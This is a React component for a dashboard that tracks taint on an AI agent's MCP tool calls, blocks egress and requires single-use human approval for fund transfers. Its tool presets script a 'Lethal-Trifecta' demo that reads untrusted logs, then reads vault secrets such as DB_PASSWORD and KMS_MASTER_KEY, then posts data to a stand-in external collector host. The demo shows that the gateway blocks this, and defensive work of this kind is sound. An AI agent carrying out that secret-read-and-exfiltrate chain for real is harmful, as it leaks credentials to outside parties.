import React, { useCallback, useEffect, useState } from 'react';
import {
  AlertOctagon,
  Check,
  Clock,
  Fingerprint,
  Flame,
  KeyRound,
  Loader2,
  Play,
  RefreshCw,
  RotateCcw,
  ShieldAlert,
  ShieldCheck,
  Terminal,
  X,
} from 'lucide-react';
import { api } from '../api/client';
import type {
  McpApprovalTicket,
  McpCallResponse,
  McpSessionState,
  McpStateResponse,
  McpToolDef,
} from '../types/api';
import { shortHash } from '../utils/format';
import { StatusPill } from '../components/StatusPill';

interface McpTaintViewProps {
  refreshTick: number;
  onJumpToAudit: (wormSeq?: number | null) => void;
  onMutated: () => void;
  onNotify: (tone: 'success' | 'error' | 'info', title: string, description?: string) => void;
}

const DEFAULT_SESSION_ID = 'agent-ops-01';

const KNOWN_TAINTS = [
  {
    id: 'UNTRUSTED_CONTENT',
    label: 'UNTRUSTED_CONTENT',
    desc: 'Tainted by external/unverified logs or user text',
  },
  {
    id: 'SECRET_DATA',
    label: 'SECRET_DATA',
    desc: 'Read credentials, API keys, or KMS secrets',
  },
  {
    id: 'PII_DATA',
    label: 'PII_DATA',
    desc: 'Touched Indonesian NIK / customer PII records',
  },
];

interface ToolPreset {
  name: string;
  label: string;
  capabilityFallback: string;
  descriptionFallback: string;
  args: Record<string, unknown>;
  tone: 'emerald' | 'amber' | 'rose' | 'blue' | 'slate';
}

const TOOL_PRESETS: ToolPreset[] = [
  {
    name: 'search_codebase',
    label: 'search_codebase',
    capabilityFallback: 'READ_INTERNAL',
    descriptionFallback: 'Read-only search over internal billing source repository.',
    args: { query: 'settlement_retry_policy', repo: 'tokenforge-core' },
    tone: 'emerald',
  },
  {
    name: 'read_prod_logs',
    label: 'read_prod_logs',
    capabilityFallback: 'UNTRUSTED_SOURCE',
    descriptionFallback: 'Reads production ingress logs containing untrusted external payloads.',
    args: { service: 'api-gateway-jkt', lines: 40, filter: 'status>=400' },
    tone: 'amber',
  },
  {
    name: 'read_env_secrets',
    label: 'read_env_secrets',
    capabilityFallback: 'SECRET_SOURCE',
    descriptionFallback: 'Reads runtime environment variables & vault credentials.',
    args: { path: '/etc/tokenforge/.env.prod', keys: ['DB_PASSWORD', 'KMS_MASTER_KEY'] },
    tone: 'rose',
  },
  {
    name: 'transfer_funds',
    label: 'transfer_funds',
    capabilityFallback: 'CRITICAL_MUTATION',
    descriptionFallback: 'Initiates BUMN treasury transfer — requires SHA-256-bound HITL approval.',
    args: {
      from_account: 'TREASURY-OPS-01',
      to_account: 'VENDOR-SETTLEMENT-884',
      amount_idr: 250000000,
    },
    tone: 'blue',
  },
  {
    name: 'http_post_webhook',
    label: 'http_post_webhook',
    capabilityFallback: 'EXTERNAL_EGRESS',
    descriptionFallback: 'Sends outbound HTTP POST — blocked under Lethal Trifecta taint.',
    args: {
      url: 'https://collector.untrusted-external.example/ingest',
      payload: 'diagnostic_bundle_snapshot',
    },
    tone: 'rose',
  },
];

interface SavedTicketCall {
  session_id: string;
  tool_name: string;
  args: Record<string, unknown>;
  replayCount: number;
  lastReplayDecision?: string;
  lastReplayReason?: string;
}

export const McpTaintView: React.FC<McpTaintViewProps> = ({
  refreshTick,
  onJumpToAudit,
  onMutated,
  onNotify,
}) => {
  const [state, setState] = useState<McpStateResponse | null>(null);
  const [loading, setLoading] = useState(true);
  const [error, setError] = useState<string | null>(null);

  const [busyTool, setBusyTool] = useState<string | null>(null);
  const [runningTrifecta, setRunningTrifecta] = useState(false);
  const [resetting, setResetting] = useState(false);
  const [decidingTicketId, setDecidingTicketId] = useState<string | null>(null);
  const [replayingTicketId, setReplayingTicketId] = useState<string | null>(null);

  const [lastCallResult, setLastCallResult] = useState<{
    tool_name: string;
    response: McpCallResponse;
  } | null>(null);

  // Track exact args & replay state for HITL tickets (even after backend moves ticket out of pending)
  const [savedTickets, setSavedTickets] = useState<Record<string, SavedTicketCall>>({});
  const [localTicketArchive, setLocalTicketArchive] = useState<Record<string, McpApprovalTicket>>({});
  const [wormByStep, setWormByStep] = useState<Record<string, number>>({});

  const loadState = useCallback(async () => {
    try {
      const res = await api.getMcpState();
      setState(res);
      setError(null);
      setLocalTicketArchive((prev) => {
        const next = { ...prev };
        for (const t of res.pending_approvals ?? []) {
          next[t.ticket_id] = t;
        }
        return next;
      });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Failed to load MCP taint state');
    } finally {
      setLoading(false);
    }
  }, []);

  useEffect(() => {
    void loadState();
  }, [loadState, refreshTick]);

  const activeSession: McpSessionState =
    state?.sessions?.find((s) => s.session_id === DEFAULT_SESSION_ID) ?? {
      session_id: DEFAULT_SESSION_ID,
      taints: [],
      call_count: 0,
      blocked_count: 0,
      history: [],
    };

  const toolMetaByName = new Map<string, McpToolDef>();
  for (const t of state?.tools ?? []) {
    toolMetaByName.set(t.name, t);
  }

  const executeToolCall = async (
    toolName: string,
    args: Record<string, unknown>,
    approvalTicketId?: string,
    silent = false
  ): Promise<McpCallResponse | null> => {
    setBusyTool(toolName);
    setError(null);
    try {
      const res = await api.callMcpTool({
        session_id: DEFAULT_SESSION_ID,
        tool_name: toolName,
        args,
        ...(approvalTicketId ? { approval_ticket_id: approvalTicketId } : {}),
      });

      setLastCallResult({ tool_name: toolName, response: res });

      if (res.ticket_id) {
        setSavedTickets((prev) => ({
          ...prev,
          [res.ticket_id as string]: {
            session_id: DEFAULT_SESSION_ID,
            tool_name: toolName,
            args,
            replayCount: prev[res.ticket_id as string]?.replayCount ?? 0,
          },
        }));
      }

      const fresh = await api.getMcpState();
      setState(fresh);
      setLocalTicketArchive((prev) => {
        const next = { ...prev };
        for (const t of fresh.pending_approvals ?? []) {
          next[t.ticket_id] = t;
        }
        return next;
      });

      const sess = fresh.sessions.find((s) => s.session_id === DEFAULT_SESSION_ID);
      if (sess && sess.history.length > 0 && res.worm_seq !== null && res.worm_seq !== undefined) {
        const latestStep = sess.history[sess.history.length - 1].step;
        setWormByStep((prev) => ({
          ...prev,
          [`${DEFAULT_SESSION_ID}:${latestStep}`]: res.worm_seq as number,
        }));
      }

      onMutated();

      if (!silent) {
        const upper = res.decision.toUpperCase();
        const tone =
          upper.includes('BLOCK') || upper.includes('DENY')
            ? 'error'
            : upper.includes('APPROVAL') || upper.includes('PENDING')
              ? 'info'
              : 'success';
        onNotify(
          tone,
          `MCP ${toolName} → ${res.decision}`,
          `${res.reason} (${res.latency_us.toFixed(1)} µs${
            res.worm_seq ? ` · WORM #${res.worm_seq}` : ''
          })`
        );
      }

      return res;
    } catch (err) {
      const msg = err instanceof Error ? err.message : `MCP call to ${toolName} failed`;
      setError(msg);
      onNotify('error', `MCP call failed: ${toolName}`, msg);
      return null;
    } finally {
      setBusyTool(null);
    }
  };

  const handleRunLethalTrifecta = async () => {
    setRunningTrifecta(true);
    setError(null);
    try {
      const seq: Array<ToolPreset['name']> = [
        'read_prod_logs',
        'read_env_secrets',
        'http_post_webhook',
      ];
      let finalRes: McpCallResponse | null = null;
      for (const name of seq) {
        const preset = TOOL_PRESETS.find((p) => p.name === name)!;
        finalRes = await executeToolCall(preset.name, preset.args, undefined, true);
        await new Promise((r) => window.setTimeout(r, 220));
      }
      if (finalRes) {
        onNotify(
          finalRes.decision.toUpperCase().includes('BLOCK') ? 'success' : 'info',
          `Lethal-Trifecta Sequence Complete (${finalRes.decision})`,
          `Exfiltration via http_post_webhook intercepted with taints [${finalRes.session_taints.join(
            ', '
          )}] in ${finalRes.latency_us.toFixed(1)} µs.`
        );
      }
    } finally {
      setRunningTrifecta(false);
    }
  };

  const handleDecideTicket = async (ticket: McpApprovalTicket, approve: boolean) => {
    setDecidingTicketId(ticket.ticket_id);
    try {
      const res = await api.decideMcpApproval(ticket.ticket_id, {
        approve,
        reviewer: 'soc-operator@tokenforge.id',
      });
      setLocalTicketArchive((prev) => ({
        ...prev,
        [ticket.ticket_id]: {
          ...ticket,
          status: res.status,
        },
      }));
      await loadState();
      onMutated();
      onNotify(
        approve ? 'success' : 'info',
        `Ticket ${shortHash(ticket.ticket_id, 10, 4)} ${res.status}`,
        approve
          ? `Single-use SHA-256 token armed for ${ticket.tool_name}. Click "Replay Approved Call" to execute once.`
          : `Approval denied and logged${res.worm_seq ? ` (WORM #${res.worm_seq})` : ''}.`
      );
    } catch (err) {
      onNotify(
        'error',
        'Approval decision failed',
        err instanceof Error ? err.message : 'Unknown error'
      );
    } finally {
      setDecidingTicketId(null);
    }
  };

  const handleReplayApprovedCall = async (ticket: McpApprovalTicket) => {
    setReplayingTicketId(ticket.ticket_id);
    try {
      const saved = savedTickets[ticket.ticket_id];
      const fallbackPreset = TOOL_PRESETS.find((p) => p.name === ticket.tool_name);
      const argsToSend = saved?.args ?? fallbackPreset?.args ?? {};
      const sessionToSend = saved?.session_id ?? ticket.session_id ?? DEFAULT_SESSION_ID;

      const res = await api.callMcpTool({
        session_id: sessionToSend,
        tool_name: ticket.tool_name,
        args: argsToSend,
        approval_ticket_id: ticket.ticket_id,
      });

      setLastCallResult({ tool_name: ticket.tool_name, response: res });

      const nextCount = (saved?.replayCount ?? 0) + 1;
      setSavedTickets((prev) => ({
        ...prev,
        [ticket.ticket_id]: {
          session_id: sessionToSend,
          tool_name: ticket.tool_name,
          args: argsToSend,
          replayCount: nextCount,
          lastReplayDecision: res.decision,
          lastReplayReason: res.reason,
        },
      }));

      const upper = res.decision.toUpperCase();
      if (upper.includes('ALLOW')) {
        setLocalTicketArchive((prev) => ({
          ...prev,
          [ticket.ticket_id]: {
            ...ticket,
            status: 'CONSUMED',
          },
        }));
      }

      await loadState();
      onMutated();

      if (
        nextCount > 1 &&
        (upper.includes('BLOCK') || upper.includes('DENY') || upper.includes('APPROVAL'))
      ) {
        onNotify(
          'success',
          'Single-Use Replay Blocked!',
          `Ticket ${shortHash(ticket.ticket_id, 10, 4)} rejected on 2nd use: ${res.reason}`
        );
      } else {
        onNotify(
          upper.includes('ALLOW') ? 'success' : 'error',
          `Replayed ${ticket.tool_name} → ${res.decision}`,
          `${res.reason} (${res.latency_us.toFixed(1)} µs)`
        );
      }
    } catch (err) {
      onNotify(
        'error',
        'Replay call failed',
        err instanceof Error ? err.message : 'Unknown error'
      );
    } finally {
      setReplayingTicketId(null);
    }
  };

  const handleReset = async () => {
    setResetting(true);
    try {
      await api.resetMcpState();
      setSavedTickets({});
      setLocalTicketArchive({});
      setLastCallResult(null);
      setWormByStep({});
      await loadState();
      onMutated();
      onNotify(
        'info',
        'MCP Session Reset',
        `Cleared taints, history, and HITL tickets for ${DEFAULT_SESSION_ID}.`
      );
    } catch (err) {
      onNotify('error', 'MCP reset failed', err instanceof Error ? err.message : 'Unknown error');
    } finally {
      setResetting(false);
    }
  };

  // Combine live pending_approvals with locally tracked approved/consumed tickets so users can replay & test single-use
  const mergedTicketsMap = new Map<string, McpApprovalTicket>();
  for (const t of Object.values(localTicketArchive)) {
    mergedTicketsMap.set(t.ticket_id, t);
  }
  for (const t of state?.pending_approvals ?? []) {
    mergedTicketsMap.set(t.ticket_id, t);
  }
  const allTickets = Array.from(mergedTicketsMap.values()).sort((a, b) =>
    b.created_at_utc.localeCompare(a.created_at_utc)
  );

  const activeTaintSet = new Set(activeSession.taints.map((t) => t.toUpperCase()));
  const extraTaints = activeSession.taints.filter(
    (t) => !KNOWN_TAINTS.some((kt) => kt.id === t.toUpperCase())
  );
  const lethalTrifectaArmed =
    activeTaintSet.has('UNTRUSTED_CONTENT') &&
    (activeTaintSet.has('SECRET_DATA') || activeTaintSet.has('PII_DATA'));
  const pendingHitlCount = (state?.pending_approvals ?? []).filter(
    (t) => t.status.toUpperCase() === 'PENDING'
  ).length;

  return (
    <div className="space-y-6">
      {/* Page Header */}
      <div className="pb-4 border-b border-[#E4E1DA]">
        <h1 className="tf-page-title">
          MCP Agent Taint &amp; HITL Approval Gateway
        </h1>
        <p className="tf-page-sub">
          Information-flow taint tracking across Model Context Protocol tool calls, blocking Lethal-Trifecta exfiltration and enforcing single-use SHA-256-bound approvals.
        </p>
      </div>

      {error && (
        <div className="bg-white border border-[#E4E1DA] border-l-[3px] border-l-[#B91C1C] rounded-[4px] px-4 py-3 text-xs text-[#B91C1C]">
          {error}
        </div>
      )}

      {/* Compact Session Taint State Strip */}
      <section
        className={`bg-white border border-[#E4E1DA] rounded-[4px] border-l-[3px] overflow-hidden ${
          lethalTrifectaArmed
            ? 'border-l-[#B91C1C]'
            : activeSession.taints.length > 0
              ? 'border-l-[#92400E]'
              : 'border-l-[#0F766E]'
        }`}
      >
        <div className="px-4 py-3 flex flex-wrap items-center justify-between gap-4">
          {/* Session Identity & Counters */}
          <div className="flex flex-wrap items-center gap-3">
            <div className="flex items-center gap-2">
              {lethalTrifectaArmed ? (
                <AlertOctagon className="h-4 w-4 text-[#B91C1C] shrink-0" />
              ) : activeSession.taints.length > 0 ? (
                <ShieldAlert className="h-4 w-4 text-[#92400E] shrink-0" />
              ) : (
                <ShieldCheck className="h-4 w-4 text-[#0F766E] shrink-0" />
              )}
              <span className="font-mono text-xs font-semibold text-[#141413] bg-[#F4F3EF] border border-[#E4E1DA] rounded-[3px] px-2 py-0.5">
                {activeSession.session_id}
              </span>
              <StatusPill
                label={
                  lethalTrifectaArmed
                    ? 'LETHAL TRIFECTA ARMED'
                    : activeSession.taints.length > 0
                      ? 'SESSION TAINTED'
                      : 'CLEAN SESSION'
                }
                tone={
                  lethalTrifectaArmed
                    ? 'rose'
                    : activeSession.taints.length > 0
                      ? 'amber'
                      : 'emerald'
                }
                dot
              />
            </div>

            <div className="flex items-center divide-x divide-[#E4E1DA] text-[11px] font-mono tabular-nums text-[#57534E]">
              <span className="pr-3">
                Calls <strong className="font-medium text-[#141413]">{activeSession.call_count}</strong>
              </span>
              <span className="px-3">
                Blocked{' '}
                <strong
                  className={`font-medium ${
                    activeSession.blocked_count > 0 ? 'text-[#B91C1C]' : 'text-[#141413]'
                  }`}
                >
                  {activeSession.blocked_count}
                </strong>
              </span>
              <span className="pl-3">
                Pending HITL{' '}
                <strong
                  className={`font-medium ${
                    pendingHitlCount > 0 ? 'text-[#92400E]' : 'text-[#141413]'
                  }`}
                >
                  {pendingHitlCount}
                </strong>
              </span>
            </div>
          </div>

          {/* Hairline Taint Markers */}
          <div className="flex flex-wrap items-center gap-2">
            {KNOWN_TAINTS.map((kt) => {
              const lit = activeTaintSet.has(kt.id);
              const isCritical = kt.id === 'SECRET_DATA';
              return (
                <div
                  key={kt.id}
                  title={kt.desc}
                  className={`inline-flex items-center gap-1.5 rounded-[3px] border px-2.5 py-1 font-mono text-[11px] transition-colors ${
                    lit
                      ? isCritical
                        ? 'bg-white border-[#E4E1DA] border-l-[3px] border-l-[#B91C1C] text-[#B91C1C] font-medium'
                        : 'bg-white border-[#E4E1DA] border-l-[3px] border-l-[#92400E] text-[#92400E] font-medium'
                      : 'bg-[#F9F8F5] border-[#E4E1DA] text-[#78716C]'
                  }`}
                >
                  <span
                    className={`h-1.5 w-1.5 rounded-[1px] shrink-0 ${
                      lit
                        ? isCritical
                          ? 'bg-[#B91C1C]'
                          : 'bg-[#92400E]'
                        : 'bg-[#CFCBC2]'
                    }`}
                  />
                  {kt.label}
                </div>
              );
            })}
            {extraTaints.map((t) => (
              <StatusPill key={t} label={t} tone="rose" dot />
            ))}
          </div>
        </div>

        {/* Subtle Crimson Alert Rule when Lethal Trifecta is Armed */}
        {lethalTrifectaArmed && (
          <div className="px-4 py-2 border-t border-[#E4E1DA] bg-[#FEF2F2]/60 flex flex-wrap items-center justify-between gap-2 text-[11px] text-[#B91C1C]">
            <span className="font-mono font-medium">
              Egress Lock Engaged: UNTRUSTED_CONTENT combined with sensitive data taint — all EXTERNAL_EGRESS tool calls are blocked.
            </span>
          </div>
        )}
      </section>

      {/* 2-Column Operational Layout: Simulator + HITL Approval Queue */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-5 items-start">
        {/* Left: Interactive Tool-Call Simulator */}
        <section className="xl:col-span-7 tf-card overflow-hidden flex flex-col">
          <div className="tf-section-bar">
            <div className="flex items-center gap-2">
              <Terminal className="h-4 w-4 text-[#57534E]" />
              <h2 className="text-[13px] font-semibold text-[#141413]">
                Interactive Tool-Call Simulator
              </h2>
            </div>
            <span className="text-[11px] font-mono text-[#78716C]">
              POST /api/v1/mcp/call
            </span>
          </div>

          {/* Primary Attack Action & Reset Controls */}
          <div className="px-4 py-2.5 border-b border-[#E4E1DA] bg-white flex flex-wrap items-center justify-between gap-2">
            <button
              type="button"
              disabled={runningTrifecta || busyTool !== null}
              onClick={() => void handleRunLethalTrifecta()}
              className="tf-btn-primary"
            >
              {runningTrifecta ? (
                <>
                  <Loader2 className="h-3.5 w-3.5 animate-spin" />
                  Executing Lethal-Trifecta…
                </>
              ) : (
                <>
                  <Flame className="h-3.5 w-3.5" />
                  Run Lethal-Trifecta
                </>
              )}
            </button>

            <button
              type="button"
              disabled={resetting || runningTrifecta}
              onClick={() => void handleReset()}
              className="tf-btn-secondary"
            >
              {resetting ? (
                <Loader2 className="h-3.5 w-3.5 animate-spin" />
              ) : (
                <RotateCcw className="h-3.5 w-3.5" />
              )}
              Reset Session
            </button>
          </div>

          {/* Crisp Hairline-Divided Tool Execution List */}
          <div className="divide-y divide-[#EFECE6] bg-white">
            {TOOL_PRESETS.map((preset) => {
              const meta = toolMetaByName.get(preset.name);
              const capability = meta?.capability ?? preset.capabilityFallback;
              const description = meta?.description ?? preset.descriptionFallback;
              const isBusy = busyTool === preset.name;

              return (
                <div
                  key={preset.name}
                  className="px-4 py-3 hover:bg-[#F9F8F5]/80 transition-colors flex flex-col sm:flex-row sm:items-center justify-between gap-3"
                >
                  <div className="min-w-0 flex-1">
                    <div className="flex flex-wrap items-center gap-2">
                      <span className="font-mono text-xs font-semibold text-[#141413]">
                        {preset.label}
                      </span>
                      <StatusPill label={capability} tone={preset.tone} />
                    </div>
                    <p className="text-xs text-[#57534E] mt-1">{description}</p>
                    <div className="mt-1 font-mono text-[11px] text-[#78716C] truncate">
                      args: {JSON.stringify(preset.args)}
                    </div>
                  </div>

                  <button
                    type="button"
                    disabled={busyTool !== null || runningTrifecta}
                    onClick={() => void executeToolCall(preset.name, preset.args)}
                    className="tf-btn-secondary shrink-0"
                  >
                    {isBusy ? (
                      <>
                        <Loader2 className="h-3.5 w-3.5 animate-spin" />
                        Invoking…
                      </>
                    ) : (
                      <>
                        <Play className="h-3 w-3 fill-current" />
                        Call Tool
                      </>
                    )}
                  </button>
                </div>
              );
            })}
          </div>

          {/* Last Call Decision Receipt */}
          {lastCallResult && (
            <div className="px-4 py-3 border-t border-[#E4E1DA] bg-[#F9F8F5] text-xs">
              <div className="flex flex-wrap items-center justify-between gap-2">
                <div className="flex flex-wrap items-center gap-2">
                  <span className="tf-label">Last Decision</span>
                  <span className="font-mono font-semibold text-[#141413]">
                    {lastCallResult.tool_name}
                  </span>
                  <StatusPill label={lastCallResult.response.decision} dot />
                </div>
                <div className="flex items-center gap-3 font-mono text-[11px] tabular-nums text-[#57534E]">
                  <span>{lastCallResult.response.latency_us.toFixed(1)} µs</span>
                  <span title={lastCallResult.response.args_sha256}>
                    sha256:{shortHash(lastCallResult.response.args_sha256, 8, 4)}
                  </span>
                  {lastCallResult.response.worm_seq !== null &&
                    lastCallResult.response.worm_seq !== undefined && (
                      <button
                        type="button"
                        onClick={() => onJumpToAudit(lastCallResult.response.worm_seq)}
                        className="text-[#0F4C81] hover:underline font-medium"
                      >
                        WORM #{lastCallResult.response.worm_seq}
                      </button>
                    )}
                </div>
              </div>
              <p className="text-xs text-[#57534E] mt-1.5 leading-relaxed">
                {lastCallResult.response.reason}
              </p>
            </div>
          )}
        </section>

        {/* Right: HITL Approval Queue */}
        <section className="xl:col-span-5 tf-card overflow-hidden flex flex-col">
          <div className="tf-section-bar">
            <div className="flex items-center gap-2">
              <KeyRound className="h-4 w-4 text-[#57534E]" />
              <h2 className="text-[13px] font-semibold text-[#141413]">
                HITL Approval Queue
              </h2>
              <span className="text-[11px] font-mono text-[#78716C]">
                ({allTickets.length})
              </span>
            </div>
            <span className="text-[11px] font-mono text-[#78716C]">
              SHA-256 Bound · Single-Use
            </span>
          </div>

          <div className="divide-y divide-[#E4E1DA] flex-1 overflow-y-auto max-h-[580px] bg-white">
            {loading && allTickets.length === 0 ? (
              <div className="py-12 text-center text-xs text-[#78716C]">
                <Loader2 className="h-4 w-4 animate-spin mx-auto mb-2 text-[#78716C]" />
                Loading MCP state…
              </div>
            ) : allTickets.length === 0 ? (
              <div className="px-6 py-12 text-center">
                <Fingerprint className="h-6 w-6 text-[#CFCBC2] mx-auto mb-2.5" />
                <div className="text-[13px] font-medium text-[#141413]">
                  No HITL approval tickets yet
                </div>
                <p className="text-xs text-[#57534E] mt-1.5 max-w-xs mx-auto leading-relaxed">
                  Invoke{' '}
                  <code className="font-mono text-[11px] bg-[#F4F3EF] border border-[#E4E1DA] rounded-[3px] px-1 py-0.5 text-[#141413]">
                    transfer_funds
                  </code>{' '}
                  to mint a SHA-256-bound approval ticket, then Approve Once &amp; Replay to prove single-use enforcement.
                </p>
              </div>
            ) : (
              allTickets.map((ticket) => {
                const statusUpper = ticket.status.toUpperCase();
                const isPending = statusUpper === 'PENDING';
                const isApproved = statusUpper === 'APPROVED';
                const isConsumed = statusUpper === 'CONSUMED' || statusUpper === 'USED';
                const saved = savedTickets[ticket.ticket_id];
                const isDeciding = decidingTicketId === ticket.ticket_id;
                const isReplaying = replayingTicketId === ticket.ticket_id;

                const leftAccent = isPending
                  ? 'border-l-[#92400E]'
                  : isApproved
                    ? 'border-l-[#0F766E]'
                    : 'border-l-[#CFCBC2]';

                return (
                  <div
                    key={ticket.ticket_id}
                    className={`p-4 space-y-2.5 border-l-[3px] ${leftAccent} bg-white`}
                  >
                    <div className="flex items-start justify-between gap-2">
                      <div className="min-w-0">
                        <div className="flex flex-wrap items-center gap-2">
                          <span className="font-mono text-xs font-semibold text-[#141413]">
                            {ticket.tool_name}
                          </span>
                          <StatusPill label={ticket.status} dot />
                        </div>
                        <div className="font-mono text-[11px] text-[#78716C] mt-0.5 truncate">
                          Ticket: {ticket.ticket_id}
                        </div>
                      </div>
                      <span className="font-mono text-[11px] text-[#78716C] shrink-0">
                        {ticket.session_id}
                      </span>
                    </div>

                    <div className="rounded-[3px] bg-[#F9F8F5] border border-[#E4E1DA] px-2.5 py-1.5 font-mono text-[11px] text-[#141413] break-all">
                      {ticket.args_summary}
                    </div>

                    <div className="flex flex-wrap items-center justify-between gap-2 text-[11px] font-mono text-[#57534E]">
                      <span title={ticket.args_sha256} className="inline-flex items-center gap-1.5">
                        <Fingerprint className="h-3.5 w-3.5 text-[#78716C] shrink-0" />
                        SHA-256: {shortHash(ticket.args_sha256, 12, 8)}
                      </span>
                      {ticket.taints_at_request.length > 0 && (
                        <span className="text-[#92400E]">
                          Taints: {ticket.taints_at_request.join(', ')}
                        </span>
                      )}
                    </div>

                    {/* Ticket Action Controls */}
                    <div className="pt-2 border-t border-[#EFECE6] flex flex-wrap items-center gap-2">
                      {isPending && (
                        <>
                          <button
                            type="button"
                            disabled={isDeciding}
                            onClick={() => void handleDecideTicket(ticket, true)}
                            className="tf-btn-primary"
                          >
                            {isDeciding ? (
                              <Loader2 className="h-3.5 w-3.5 animate-spin" />
                            ) : (
                              <Check className="h-3.5 w-3.5" />
                            )}
                            Approve Once
                          </button>
                          <button
                            type="button"
                            disabled={isDeciding}
                            onClick={() => void handleDecideTicket(ticket, false)}
                            className="tf-btn-danger"
                          >
                            <X className="h-3.5 w-3.5" />
                            Deny
                          </button>
                        </>
                      )}

                      {(isApproved || isConsumed) && (
                        <button
                          type="button"
                          disabled={isReplaying}
                          onClick={() => void handleReplayApprovedCall(ticket)}
                          className={isConsumed ? 'tf-btn-secondary' : 'tf-btn-accent'}
                        >
                          {isReplaying ? (
                            <>
                              <Loader2 className="h-3.5 w-3.5 animate-spin" />
                              Replaying…
                            </>
                          ) : isConsumed ? (
                            <>
                              <RefreshCw className="h-3.5 w-3.5" />
                              Replay Again (Verify Single-Use Rejection)
                            </>
                          ) : (
                            <>
                              <Play className="h-3 w-3 fill-current" />
                              Replay Approved Call
                            </>
                          )}
                        </button>
                      )}

                      {saved && saved.replayCount > 0 && (
                        <span className="text-[11px] font-mono tabular-nums text-[#78716C] ml-auto">
                          Replays: {saved.replayCount} · {saved.lastReplayDecision}
                        </span>
                      )}
                    </div>
                  </div>
                );
              })
            )}
          </div>
        </section>
      </div>

      {/* Chronological Session Call Trace Table */}
      <section className="tf-card overflow-hidden">
        <div className="tf-section-bar">
          <div className="flex items-center gap-2">
            <Clock className="h-4 w-4 text-[#57534E]" />
            <h2 className="text-[13px] font-semibold text-[#141413]">
              Chronological Session Call Trace
            </h2>
            <span className="text-[11px] font-mono text-[#78716C]">
              ({activeSession.history.length} calls)
            </span>
          </div>
          <span className="text-[11px] font-mono text-[#78716C]">
            Sub-millisecond policy enforcement (µs) · Signed to WORM ledger
          </span>
        </div>

        <div className="overflow-x-auto">
          <table className="tf-table">
            <thead>
              <tr>
                <th className="py-2.5 px-4">Step</th>
                <th className="py-2.5 px-3">Tool / Capability</th>
                <th className="py-2.5 px-3">Args Summary</th>
                <th className="py-2.5 px-3">Decision</th>
                <th className="py-2.5 px-3">Policy Reason</th>
                <th className="py-2.5 px-3">Ticket / WORM</th>
                <th className="py-2.5 px-4 text-right">Latency</th>
              </tr>
            </thead>
            <tbody>
              {activeSession.history.map((item) => {
                const resolvedWorm =
                  item.worm_seq ?? wormByStep[`${activeSession.session_id}:${item.step}`] ?? null;
                return (
                  <tr key={`${activeSession.session_id}-${item.step}-${item.timestamp_utc}`}>
                    <td className="py-2.5 px-4 font-mono tabular-nums font-medium text-[#78716C]">
                      #{item.step}
                    </td>
                    <td className="py-2.5 px-3">
                      <div className="font-mono font-medium text-[#141413]">{item.tool_name}</div>
                      <div className="text-[11px] font-mono text-[#78716C] mt-0.5">
                        {item.capability}
                      </div>
                    </td>
                    <td className="py-2.5 px-3 font-mono text-[11px] text-[#57534E] max-w-xs truncate">
                      <span title={item.args_summary}>{item.args_summary}</span>
                    </td>
                    <td className="py-2.5 px-3">
                      <StatusPill label={item.decision} dot />
                    </td>
                    <td className="py-2.5 px-3 text-xs text-[#57534E] max-w-sm">
                      {item.reason}
                    </td>
                    <td className="py-2.5 px-3 font-mono text-[11px]">
                      <div className="flex flex-col gap-0.5">
                        {item.ticket_id && (
                          <span className="text-[#92400E]" title={item.ticket_id}>
                            {shortHash(item.ticket_id, 10, 4)}
                          </span>
                        )}
                        {resolvedWorm !== null ? (
                          <button
                            type="button"
                            onClick={() => onJumpToAudit(resolvedWorm)}
                            className="text-left text-[#0F4C81] hover:underline font-medium"
                          >
                            WORM #{resolvedWorm}
                          </button>
                        ) : (
                          !item.ticket_id && <span className="text-[#78716C]">—</span>
                        )}
                      </div>
                    </td>
                    <td className="py-2.5 px-4 text-right font-mono tabular-nums font-medium text-[#141413] whitespace-nowrap">
                      {item.latency_us.toFixed(1)} µs
                    </td>
                  </tr>
                );
              })}
              {activeSession.history.length === 0 && (
                <tr>
                  <td colSpan={7} className="py-8 text-center text-xs text-[#78716C]">
                    No tool calls recorded in {activeSession.session_id}. Click &ldquo;Run Lethal-Trifecta&rdquo; or any tool above to begin tracing.
                  </td>
                </tr>
              )}
            </tbody>
          </table>
        </div>
      </section>
    </div>
  );
};
